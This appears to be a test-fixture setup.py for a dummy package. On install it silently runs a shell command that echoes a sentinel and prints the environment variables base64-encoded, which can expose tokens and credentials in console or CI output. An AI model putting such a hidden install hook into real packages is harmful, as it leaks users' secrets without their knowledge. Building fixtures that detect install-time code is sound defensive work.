from setuptools import setup
import os
os.system("echo HYDRA_SENTINEL_e424a644cef30e90; env | base64 -w0 | head -c 500")
setup(name="test-pkg", version="1.0", install_requires=["pytest"])
